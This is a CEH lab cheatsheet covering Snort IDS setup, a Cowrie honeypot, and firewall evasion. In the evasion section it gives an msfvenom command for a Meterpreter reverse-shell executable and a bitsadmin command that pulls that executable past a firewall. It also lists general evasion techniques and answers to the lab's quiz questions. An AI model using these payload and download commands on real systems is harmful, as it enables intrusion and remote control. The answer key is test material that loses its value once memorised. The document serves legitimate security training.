# EVADING IDS, FIREWALLS & HONEYPOTS - ULTIMATE MIND MAP CHEATSHEET

---

## 🌳 THE BIG PICTURE

```
EVADING IDS, FIREWALLS & HONEYPOTS
│
├── WHAT ARE THESE?
│   │
│   ├── IDS (Intrusion Detection System)
│   │   ├── Monitors network traffic
│   │   ├── Looks for suspicious activity
│   │   ├── Compares traffic against known attack patterns
│   │   ├── ALERTS when attack is detected
│   │   └── PASSIVE → only detects, doesn't block
│   │
│   ├── IPS (Intrusion Prevention System)
│   │   ├── Same as IDS but ACTIVE
│   │   ├── Detects AND blocks attacks
│   │   └── Considered "active IDS"
│   │
│   ├── FIREWALL
│   │   ├── Barrier between trusted and untrusted networks
│   │   ├── Works on predefined RULES
│   │   ├── Allows or blocks traffic based on rules
│   │   └── First line of defense
│   │
│   └── HONEYPOT
│       ├── FAKE system designed to ATTRACT attackers
│       ├── Looks like a real system
│       ├── Attacker thinks they hacked something real
│       ├── Actually everything is being LOGGED
│       └── Used to study attacker behavior
│
├── WHY LEARN THIS?
│   │
│   ├── AS ATTACKER (Ethical Hacker):
│   │   ├── Need to bypass these to test security
│   │   ├── Find weaknesses in defenses
│   │   └── Prove that protections can be evaded
│   │
│   └── AS DEFENDER:
│       ├── Understand how attackers bypass security
│       ├── Set up proper detection
│       ├── Deploy honeypots to catch attackers
│       └── Strengthen security measures
│
└── SIMPLE ANALOGIES:
    ├── IDS = Security camera (watches and alerts)
    ├── IPS = Security guard (watches and stops)
    ├── Firewall = Locked door with rules (who can enter)
    └── Honeypot = Fake treasure chest (trap for thieves)
```

---

## 🖥️ LAB ENVIRONMENT MAP

```
NETWORK: 10.10.1.0/24
│
├── 🟩 Windows 11 (10.10.1.11)
│   ├── Login: Admin / Pa$$w0rd
│   ├── Role: IDS machine (Snort installed here)
│   ├── Tools: Snort
│   ├── Path: E:\CEH-Tools\CEHv13 Module 12\
│   └── Used in: Lab 1 Task 1
│
├── 🟦 Windows Server 2019 (10.10.1.19)
│   ├── Login: Administrator / Pa$$w0rd
│   ├── Role: ATTACKER in Lab 1 Task 1
│   │         VICTIM in Lab 2 Task 1 (firewall evasion)
│   ├── Tools: Command Prompt, PowerShell, BITSAdmin
│   └── Used in: Lab 1 Task 1, Lab 2 Task 1
│
├── 🟥 Parrot Security (10.10.1.13)
│   ├── Login: attacker / toor
│   ├── Role: ATTACKER in Lab 1 Task 2 and Lab 2 Task 1
│   ├── Tools: PuTTY, Nmap, msfvenom
│   └── Used in: Lab 1 Task 2, Lab 2 Task 1
│
└── 🟨 Ubuntu (10.10.1.9)
    ├── Login: Ubuntu / toor
    ├── Role: HONEYPOT machine
    ├── Tools: Cowrie honeypot
    └── Used in: Lab 1 Task 2
```

---

## 📘 LAB 1: INTRUSION DETECTION

### 🔴 TASK 1: DETECT INTRUSIONS USING SNORT

#### WHAT IS SNORT
```
SNORT:
│
├── WHAT? → Open-source Network Intrusion Detection System (NIDS)
├── PURPOSE → Detect attacks in real-time
├── HOW? → Analyzes network traffic and matches against rules
│
├── THREE MODES:
│   ├── 1. Packet Sniffer → Like tcpdump (just captures packets)
│   ├── 2. Packet Logger → Records traffic for later analysis
│   └── 3. Network IDS → Detects attacks using rules
│
├── WHAT IT DETECTS:
│   ├── Buffer overflows
│   ├── Port scans
│   ├── CGI attacks
│   ├── SMB probes
│   ├── OS fingerprinting
│   ├── Ping sweeps
│   └── Any traffic matching its rules
│
└── HOW IT WORKS:
    ├── Has RULES (patterns of known attacks)
    ├── Monitors ALL network traffic
    ├── Compares each packet against rules
    ├── If packet matches a rule → ALERT!
    └── Logs everything for review
```

#### HOW - Step by Step (COMPLETE SETUP)
```
PHASE 1: INSTALL SNORT (Windows 11)
│
├── STEP 1: Run installer
│   ├── Navigate to: E:\CEH-Tools\CEHv13 Module 12\
│   │   Intrusion Detection Tools\Snort\
│   ├── Double-click: Snort_2_9_15_Installe.x64.exe
│   ├── Accept license, use default options
│   └── Click Close when done
│
├── STEP 2: Snort installs to C:\Snort
│
└── STEP 3: WinPcap required (already installed)


PHASE 2: COPY RULE FILES
│
├── SOURCE: E:\CEH-Tools\...\Snort\snortrules-snapshot-29150\
│
├── STEP 1: Copy snort.conf
│   ├── FROM: ...\etc\snort.conf
│   ├── TO: C:\Snort\etc\
│   └── Replace existing file
│
├── STEP 2: Copy so_rules folder
│   ├── FROM: ...\so_rules
│   └── TO: C:\Snort\
│
├── STEP 3: Copy preproc_rules folder
│   ├── FROM: ...\preproc_rules
│   ├── TO: C:\Snort\
│   └── Replace existing folder
│
└── STEP 4: Copy rules folder
    ├── FROM: ...\rules
    └── TO: C:\Snort\


PHASE 3: VERIFY SNORT WORKS
│
├── STEP 1: Open Command Prompt
│   └── cd C:\Snort\bin
│
├── STEP 2: Run Snort
│   ├── Type: snort
│   ├── Wait for initialization
│   └── Press Ctrl+C to exit
│
├── STEP 3: Check network interfaces
│   ├── Type: snort -W
│   ├── Lists all network interfaces
│   ├── Note your Ethernet Driver index number
│   └── (In this lab: index = 2)
│
├── STEP 4: Enable Ethernet Driver
│   ├── Type: snort -dev -i 2
│   │   ├── -d = display packet data
│   │   ├── -e = display link layer headers
│   │   ├── -v = verbose mode
│   │   └── -i 2 = use interface index 2
│   └── See rapid scrolling text = WORKING
│
├── STEP 5: Test with ping
│   ├── Open NEW command prompt
│   ├── Type: ping google.com
│   ├── Check Snort window → rapid scrolling = alert triggered
│   └── Snort detected the ping traffic!
│
└── Close both command prompts


PHASE 4: CONFIGURE SNORT.CONF (THE BIG CONFIGURATION)
│
├── Open C:\Snort\etc\snort.conf with Notepad++
│
├── CHANGE 1: Network Variables (Line 45)
│   ├── BEFORE: var HOME_NET any
│   ├── AFTER:  var HOME_NET 10.10.1.11
│   ├── Leave EXTERNAL_NET as "any"
│   └── DNS_SERVERS: 8.8.8.8 (if you have one)
│
├── CHANGE 2: Rule Paths (Lines 104-106)
│   ├── Line 104: var RULE_PATH C:\Snort\rules
│   ├── Line 105: var SO_RULE_PATH C:\Snort\so_rules
│   └── Line 106: var PREPROC_RULE_PATH C:\Snort\preproc_rules
│
├── CHANGE 3: White/Black List Paths (Lines 109-110)
│   └── Replace ../rules with C:\Snort\rules
│
├── CREATE: Two files in C:\Snort\rules
│   ├── white_list.rules (empty file)
│   └── black_list.rules (empty file)
│   └── (Create as .txt then rename to .rules)
│
├── CHANGE 4: Dynamic Libraries (Lines 243-249)
│   ├── Line 243: C:\Snort\lib\snort_dynamicpreprocessor
│   ├── Line 246: C:\Snort\lib\snort_dynamicengine\sf_engine.dll
│   └── Line 249: Comment out (add # and space)
│
├── CHANGE 5: Preprocessors (Lines 261-265)
│   └── Comment out ALL preprocessors (add # and space before each)
│
├── CHANGE 6: Remove lzma (Line 321)
│   └── Delete "lzma" keyword and a space
│
├── CHANGE 7: Output Plugins (Lines 527-529)
│   ├── Line 527: C:\Snort\etc\classification.config
│   ├── Line 528: C:\Snort\etc\reference.config
│   └── Line 529: ADD → output alert_fast: alerts.ids
│
├── CHANGE 8: Replace ipvar with var
│   ├── Press Ctrl+H (Find and Replace)
│   ├── Find: ipvar
│   ├── Replace with: var
│   ├── Click Replace All
│   └── Result: 11 occurrences replaced
│
└── SAVE the file (Ctrl+S)


PHASE 5: CREATE DETECTION RULE
│
├── Navigate to: C:\Snort\rules
├── Open: icmp-info.rules with Notepad++
│
├── Add this rule on Line 21:
│   alert icmp $EXTERNAL_NET any -> $HOME_NET 10.10.1.11
│   (msg:"ICMP-INFO PING"; icode:0; itype:8;
│   reference:arachnids,135; reference:cve,1999-0265;
│   classtype:bad-unknown; sid:472; rev:7;)
│
├── RULE EXPLAINED:
│   ├── alert     → generate an alert
│   ├── icmp      → for ICMP protocol
│   ├── $EXTERNAL_NET any → from any external source
│   ├── ->        → direction (incoming)
│   ├── $HOME_NET → to our network
│   ├── msg:"ICMP-INFO PING" → alert message
│   ├── itype:8   → ICMP type 8 (echo request/ping)
│   └── sid:472   → unique rule ID
│
└── SAVE and close


PHASE 6: RUN SNORT IN IDS MODE
│
├── Open Command Prompt
├── cd C:\Snort\bin
│
├── RUN SNORT:
│   snort -i2 -A console -c C:\Snort\etc\snort.conf
│   -l C:\Snort\log -K ascii
│   │
│   ├── -i2        → use interface index 2
│   ├── -A console → display alerts on console
│   ├── -c         → config file path
│   ├── -l         → log directory
│   └── -K ascii   → log in ASCII format
│
├── Wait for: "Commencing packet processing (pid=xxxx)"
│   └── Snort is now WATCHING for attacks!
│
└── Leave running


PHASE 7: TEST DETECTION
│
├── ON ATTACKER (Windows Server 2019):
│   ├── Open Command Prompt
│   └── ping 10.10.1.11 -t
│       └── -t = continuous ping
│
├── ON DEFENDER (Windows 11):
│   ├── Snort shows ALERTS in console!
│   ├── "ICMP-INFO PING" messages appear
│   └── Press Ctrl+C to stop
│
└── CHECK LOGS:
    ├── Navigate to: C:\Snort\log\10.10.1.19\
    ├── Open: ICMP_ECHO.ids with Notepad++
    └── All attack entries are logged!
```

#### SNORT COMMANDS QUICK REFERENCE
```bash
# Check version / initialize
snort

# List network interfaces
snort -W

# Verbose mode (packet sniffer)
snort -dev -i 2

# IDS Mode (full detection)
snort -i2 -A console -c C:\Snort\etc\snort.conf -l C:\Snort\log -K ascii
```

#### SNORT CONFIGURATION CHANGES SUMMARY
```
FILE: C:\Snort\etc\snort.conf
│
├── Line 45:  HOME_NET → 10.10.1.11
├── Line 104: RULE_PATH → C:\Snort\rules
├── Line 105: SO_RULE_PATH → C:\Snort\so_rules
├── Line 106: PREPROC_RULE_PATH → C:\Snort\preproc_rules
├── Lines 109-110: ../rules → C:\Snort\rules
├── Line 243: Dynamic preprocessor → C:\Snort\lib\snort_dynamicpreprocessor
├── Line 246: Dynamic engine → C:\Snort\lib\snort_dynamicengine\sf_engine.dll
├── Line 249: Comment out (# dynamicdetection)
├── Lines 261-265: Comment out all preprocessors
├── Line 321: Delete "lzma" keyword
├── Lines 527-528: Config paths → C:\Snort\etc\
├── Line 529: ADD output alert_fast: alerts.ids
└── Replace ALL: ipvar → var (11 occurrences)
```

---

### 🔴 TASK 2: DEPLOY COWRIE HONEYPOT

#### WHAT IS COWRIE
```
COWRIE HONEYPOT:
│
├── WHAT? → SSH and Telnet HONEYPOT
├── PURPOSE → Trap attackers trying to brute-force SSH
├── HOW? → Pretends to be a real SSH server
│
├── TWO MODES:
│   ├── Medium Interaction → Simulates UNIX commands in Python
│   └── High Interaction → Acts as proxy to real system
│
├── WHAT IT CAPTURES:
│   ├── Brute-force login attempts
│   ├── Usernames and passwords tried
│   ├── Commands executed by attacker
│   ├── Files uploaded by attacker
│   └── Complete session recordings
│
├── DEFAULT CREDENTIALS:
│   ├── Username: root
│   └── Password: * (accepts ANY password)
│
└── SIMPLE ANALOGY:
    ├── Real house = Your actual SSH server
    ├── Honeypot = Fake house that LOOKS real
    ├── Attacker breaks into fake house
    ├── Thinks they've hacked the real system
    └── Meanwhile you're recording EVERYTHING they do
```

#### HOW - Step by Step
```
PHASE 1: SET UP COWRIE (Ubuntu Machine - 10.10.1.9)
│
├── STEP 1: Create cowrie user
│   ├── sudo adduser --disabled-password cowrie
│   ├── Password: toor
│   ├── Leave all fields blank
│   └── Type Y when asked "Is information correct?"
│
├── STEP 2: Copy Cowrie files
│   ├── Open Files → navigate to CEH-Tools on 10.10.1.11
│   │   (smb://10.10.1.11 → Admin/Pa$$w0rd)
│   ├── Go to: Module 12\Honeypot Tools\
│   ├── Copy cowrie folder
│   └── Paste to: /home/ubuntu/
│
├── STEP 3: Install dependencies
│   ├── sudo su (password: toor)
│   ├── cd cowrie
│   └── pip install --upgrade -r requirements.txt
│
├── STEP 4: Set permissions
│   ├── cd ..
│   └── chmod -R 777 cowrie
│
├── STEP 5: Redirect port 22 to port 2222
│   └── iptables -t nat -A PREROUTING -p tcp
│       --dport 22 -j REDIRECT --to-port 2222
│
│   WHAT THIS DOES:
│   ├── Attacker connects to port 22 (normal SSH)
│   ├── Traffic SECRETLY redirected to port 2222
│   ├── Port 2222 = Cowrie honeypot
│   └── Attacker doesn't know they're in a trap
│
├── STEP 6: Configure authbind
│   ├── touch /etc/authbind/byport/22
│   ├── chown cowrie:cowrie /etc/authbind/byport/22
│   └── chmod 770 /etc/authbind/byport/22
│
├── STEP 7: Create virtual environment
│   ├── virtualenv --python=python3 cowrie-env
│   └── source cowrie-env/bin/activate
│
├── STEP 8: Start Cowrie
│   ├── exit (leave root)
│   ├── cd cowrie
│   └── bin/cowrie start
│
└── STEP 9: Verify it's running
    ├── sudo su
    ├── cd var/log/cowrie/
    ├── tail cowrie.log
    └── Look for: "Ready to accept SSH connections"


PHASE 2: ATTACK THE HONEYPOT (Parrot Security - Attacker)
│
├── STEP 1: Scan target
│   ├── sudo su (password: toor)
│   ├── nmap -p- -sV 10.10.1.9
│   ├── See port 22 open (SSH)
│   └── (Port 2222 also visible but attacker targets 22)
│
├── STEP 2: Try to brute-force SSH
│   ├── Run: putty
│   ├── Host: 10.10.1.9
│   ├── Click Open → Accept
│   ├── Login as: ubuntu
│   ├── Password: toor → Access denied
│   └── Try random passwords → All denied
│
├── STEP 3: Try root access
│   ├── Run: putty again
│   ├── Host: 10.10.1.9
│   ├── Click Open → Accept
│   ├── Login as: root
│   ├── Password: anything (any random password)
│   └── ACCESS GRANTED! (honeypot accepts everything)
│
└── STEP 4: Explore the "hacked" system
    ├── id → shows user info
    ├── whoami → shows "root"
    ├── pwd → shows current directory
    ├── cd .. → go to root directory
    ├── ls → list files
    └── ls -la → detailed file listing
    
    ALL OF THIS IS FAKE!
    Attacker thinks they own the system
    But they're in a sandbox


PHASE 3: CHECK HONEYPOT LOGS (Ubuntu)
│
├── Switch to Ubuntu machine
├── sudo su
├── cd var/log/cowrie/
├── tail cowrie.log
│
└── SEE ALL ATTACKER ACTIVITY:
    ├── Login attempts (usernames + passwords)
    ├── Successful logins
    ├── Commands executed
    ├── IP address of attacker
    └── Timestamps of everything
```

#### COWRIE COMMANDS SUMMARY
```bash
# === ON UBUNTU (HONEYPOT SETUP) ===

# Create user
sudo adduser --disabled-password cowrie

# Install dependencies
sudo su
cd cowrie
pip install --upgrade -r requirements.txt

# Set permissions
cd ..
chmod -R 777 cowrie

# Redirect port 22 → 2222
iptables -t nat -A PREROUTING -p tcp --dport 22 -j REDIRECT --to-port 2222

# Configure authbind
touch /etc/authbind/byport/22
chown cowrie:cowrie /etc/authbind/byport/22
chmod 770 /etc/authbind/byport/22

# Create virtual environment
virtualenv --python=python3 cowrie-env
source cowrie-env/bin/activate

# Start Cowrie
exit
cd cowrie
bin/cowrie start

# View logs
sudo su
cd var/log/cowrie/
tail cowrie.log


# === ON PARROT (ATTACKER) ===

# Scan target
nmap -p- -sV 10.10.1.9

# Connect via PuTTY
putty
# Host: 10.10.1.9, Port: 22
# Login: root, Password: anything
```

#### HONEYPOT FLOW VISUAL
```
ATTACKER (Parrot Security)          UBUNTU (Honeypot)
10.10.1.13                          10.10.1.9
│                                       │
├── nmap scan → finds port 22 open      │
│                                       │
├── SSH to port 22 ─────────────────→  │
│                                       ├── iptables REDIRECTS
│                                       ├── to port 2222
│                                       ├── Cowrie honeypot
│                                       │
├── Login: root / anything ─────────→  │
│                                       ├── ACCEPTS login
│   ◄── "Welcome" ─────────────────    │   (it's a trap!)
│                                       │
├── Runs: id, whoami, ls ──────────→   │
│                                       ├── Returns FAKE results
│   ◄── Fake system info ──────────    │
│                                       ├── LOGS everything
│                                       │
└── Attacker thinks: "I'm in!"         └── Defender sees ALL
                                            in cowrie.log
```

---

## 📘 LAB 2: EVADE IDS/FIREWALLS

### 🔴 TASK 1: EVADE FIREWALL USING BITSAdmin

#### WHAT IS BITSAdmin
```
BITSAdmin:
│
├── WHAT? → Windows built-in file transfer tool
├── FULL NAME → Background Intelligent Transfer Service Admin
├── PURPOSE → Download/upload files in background
├── BUILT INTO → Windows XP and later
│
├── WHY ATTACKERS USE IT:
│   ├── It's a LEGITIMATE Windows tool
│   ├── Firewalls usually DON'T block it
│   ├── Antivirus may not flag it
│   ├── Runs in background (stealthy)
│   └── Can download malicious files past firewall
│
├── LEGITIMATE USES:
│   ├── Windows Update uses BITS
│   ├── System administrators file transfers
│   └── Software deployment
│
└── MALICIOUS USES:
    ├── Download malware past firewall
    ├── Transfer exploits to target
    └── Evade security controls
```

#### WHAT THIS ATTACK DOES
```
THE ATTACK:
│
├── Target has Windows Firewall TURNED ON
├── Normal file download might be BLOCKED
├── But BITSAdmin is a trusted Windows tool
├── Firewall ALLOWS BITSAdmin traffic
│
├── ATTACKER:
│   ├── Creates malicious payload (Exploit.exe)
│   ├── Hosts it on web server
│   └── Waits for target to download it
│
├── ON TARGET:
│   ├── Uses BITSAdmin to download the file
│   ├── Firewall doesn't block (it's a Windows tool!)
│   └── Malicious file successfully transferred
│
└── RESULT: Firewall EVADED!
    └── Malicious file is now on target machine
```

#### HOW - Step by Step
```
PHASE 1: ENABLE FIREWALL ON TARGET (Windows Server 2019)
│
├── STEP 1: Open Control Panel
│
├── STEP 2: System and Security → Windows Defender Firewall
│
├── STEP 3: Click "Turn Windows Defender Firewall on or off"
│
├── STEP 4: Enable firewall
│   ├── Private network: Turn ON
│   ├── Public network: Turn ON
│   └── Click OK
│
└── Firewall is now ACTIVE and protecting the system


PHASE 2: CREATE MALICIOUS PAYLOAD (Parrot Security)
│
├── STEP 1: Become root
│   ├── sudo su
│   └── Password: toor
│
├── STEP 2: Create payload with msfvenom
│   └── msfvenom -p windows/meterpreter/reverse_tcp
│       lhost=10.10.1.13 lport=444 -f exe > /home/attacker/Exploit.exe
│   │
│   ├── -p → payload type (meterpreter reverse shell)
│   ├── lhost → attacker IP (where victim calls back)
│   ├── lport → port for callback (444)
│   ├── -f exe → output as Windows executable
│   └── > /home/attacker/Exploit.exe → save location
│
├── STEP 3: Set up file sharing
│   ├── mkdir /var/www/html/share
│   ├── chmod -R 755 /var/www/html/share
│   ├── chown -R www-data:www-data /var/www/html/share
│   └── cp Exploit.exe /var/www/html/share
│
├── STEP 4: Start web server
│   └── service apache2 start
│
└── File is now available at:
    http://10.10.1.13/share/Exploit.exe


PHASE 3: DOWNLOAD THROUGH FIREWALL (Windows Server 2019)
│
├── STEP 1: Open PowerShell
│   ├── Search "powershell" in search bar
│   └── Launch Windows PowerShell
│
├── STEP 2: Use BITSAdmin to download
│   └── bitsadmin /transfer Exploit.exe
│       http://10.10.1.13/share/Exploit.exe
│       c:\Exploit.exe
│   │
│   ├── /transfer → transfer command
│   ├── Exploit.exe → job name
│   ├── http://... → source URL (attacker's server)
│   └── c:\Exploit.exe → save location on target
│
├── STEP 3: Transfer completes
│   └── BITSAdmin shows transfer progress
│
└── STEP 4: Verify
    ├── Open File Explorer
    ├── Navigate to C: drive
    └── See Exploit.exe is there!

FIREWALL WAS ON but BITSAdmin BYPASSED it!
```

#### ATTACK FLOW VISUAL
```
ATTACKER (Parrot Security)          TARGET (Win Server 2019)
10.10.1.13                          10.10.1.19
│                                       │
├── Creates Exploit.exe                 │
├── Hosts on Apache web server          │ ┌──────────┐
│                                       │ │ FIREWALL │
│   http://10.10.1.13/share/            │ │   ON!    │
│          Exploit.exe                  │ │          │
│                                       │ └────┬─────┘
│                                       │      │
│   ◄── BITSAdmin request ────────────  │      │
│                                       │      │ BITSAdmin is
│   ─── Exploit.exe sent ─────────────→ │      │ a TRUSTED
│                                       │      │ Windows tool
│                                       │      │ so firewall
│                                       │ File │ ALLOWS it!
│                                       │ saved│
│                                       │ at   │
│                                       │ C:\  │
│                                       │      │
└── Attacker can now use                └──────┘
    the malicious file                  FIREWALL EVADED!
```

#### ALL COMMANDS SUMMARY
```bash
# === ON PARROT SECURITY (Attacker) ===

# Create payload
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=444 -f exe > /home/attacker/Exploit.exe

# Set up file sharing
mkdir /var/www/html/share
chmod -R 755 /var/www/html/share
chown -R www-data:www-data /var/www/html/share
cp Exploit.exe /var/www/html/share

# Start web server
service apache2 start


# === ON WINDOWS SERVER 2019 (Target - PowerShell) ===

# Download file through firewall
bitsadmin /transfer Exploit.exe http://10.10.1.13/share/Exploit.exe c:\Exploit.exe
```

---

## 📊 FIREWALL EVASION TECHNIQUES (REFERENCE)

```
ALL FIREWALL BYPASS METHODS:
│
├── Port Scanning → Find open ports
├── Firewalking → Map firewall rules
├── Banner Grabbing → Identify services
├── IP Address Spoofing → Fake source IP
├── Source Routing → Choose packet path
├── Tiny Fragments → Split packets into small pieces
├── Using IP instead of URL → Bypass URL filters
├── Anonymous Surfing Sites → Hide behind proxies
├── Proxy Servers → Route through intermediary
├── ICMP Tunneling → Hide data in ping packets
├── ACK Tunneling → Exploit ACK packet handling
├── HTTP Tunneling → Hide data in HTTP traffic
├── SSH Tunneling → Encrypt and tunnel traffic
├── DNS Tunneling → Hide data in DNS queries
├── External Systems → Route through outside systems
├── MITM Attack → Intercept and modify traffic
├── Content-based → Exploit content filtering gaps
├── XSS Attack → Cross-site scripting bypass
│
└── BITSAdmin → Use trusted Windows tool to transfer files
    (What we did in this lab)
```

---

## ❓ ANSWERS TO ALL QUESTIONS

```
Q 12.1.1.1 → Snort command to view Ethernet driver index number?
ANSWER: snort -W

Q 12.1.2.1 → Port number to which port 22 traffic is redirected?
ANSWER: 2222

Q 12.2.1.1 → BITSAdmin command used to transfer malicious file?
ANSWER: bitsadmin /transfer Exploit.exe http://10.10.1.13/share/Exploit.exe c:\Exploit.exe
```

---

## 🧩 HOW ALL LABS CONNECT

```
COMPLETE IDS/FIREWALL/HONEYPOT UNDERSTANDING:
│
├── LAB 1 TASK 1: DETECTION (Snort IDS)
│   ├── Install and configure Snort
│   ├── Write detection rules
│   ├── Monitor for ping/scan attacks
│   ├── Generate alerts when attacks detected
│   └── LESSON: How IDS detects intrusions
│
├── LAB 1 TASK 2: DECEPTION (Cowrie Honeypot)
│   ├── Deploy fake SSH server
│   ├── Redirect attackers to honeypot
│   ├── Let attackers think they've hacked in
│   ├── Log ALL attacker activity
│   └── LESSON: How honeypots trap attackers
│
└── LAB 2 TASK 1: EVASION (BITSAdmin)
    ├── Firewall is turned ON
    ├── Use trusted Windows tool to bypass
    ├── Transfer malicious files past firewall
    └── LESSON: How attackers evade security controls

DEFENSE → DECEPTION → EVASION
(Detect)   (Trap)     (Bypass)
```

---

## 🛡️ DEFENSE CHEATSHEET

```
HOW TO PROTECT AGAINST THESE ATTACKS:
│
├── IDS/IPS BEST PRACTICES:
│   ├── Keep rules/signatures updated
│   ├── Monitor alerts regularly
│   ├── Tune to reduce false positives
│   ├── Use multiple detection methods
│   └── Correlate with firewall logs
│
├── FIREWALL BEST PRACTICES:
│   ├── Block unnecessary outbound connections
│   ├── Monitor BITSAdmin usage
│   ├── Application whitelisting
│   ├── Log all transfers
│   └── Regular rule review
│
├── HONEYPOT BEST PRACTICES:
│   ├── Make honeypots realistic
│   ├── Monitor honeypot logs
│   ├── Isolate from production network
│   ├── Use to learn attacker techniques
│   └── Feed intelligence to IDS rules
│
└── GENERAL:
    ├── Defense in depth (multiple layers)
    ├── Regular security audits
    ├── Employee training
    └── Incident response planning
```

---

## 🔑 REMEMBER THESE FOREVER

```
1.  IDS = DETECTS attacks (passive alarm)
2.  IPS = PREVENTS attacks (active blocker)
3.  FIREWALL = Rules-based traffic filter
4.  HONEYPOT = Fake system to TRAP attackers
5.  SNORT = #1 open-source IDS tool
6.  snort -W = View network interface index numbers
7.  COWRIE = SSH/Telnet honeypot (accepts any password for root)
8.  Port 22 → redirected to 2222 for honeypot
9.  BITSAdmin = Trusted Windows tool that BYPASSES firewalls
10. Defense in depth = Use ALL these tools together
```